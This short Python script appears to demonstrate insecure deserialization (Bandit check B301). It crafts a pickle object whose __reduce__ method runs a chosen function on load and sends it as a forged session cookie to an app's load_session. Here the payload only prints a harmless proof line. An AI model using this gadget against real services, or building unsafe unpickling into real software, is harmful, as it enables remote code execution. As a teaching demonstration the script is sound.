"""B301: unpickling attacker-controlled bytes runs attacker-chosen code."""
import pickle

import _common  # noqa: F401
from app.service import load_session


class Payload:
    def __reduce__(self):
        # pickle stores "call this function with these arguments" and does it on load.
        return (print, ("    [proof] this line was printed BY pickle.loads(), not by the app",))


cookie = pickle.dumps(Payload())          # what an attacker sends instead of a real session
print(f"    attacker 'session cookie': {len(cookie)} bytes")
load_session(cookie)
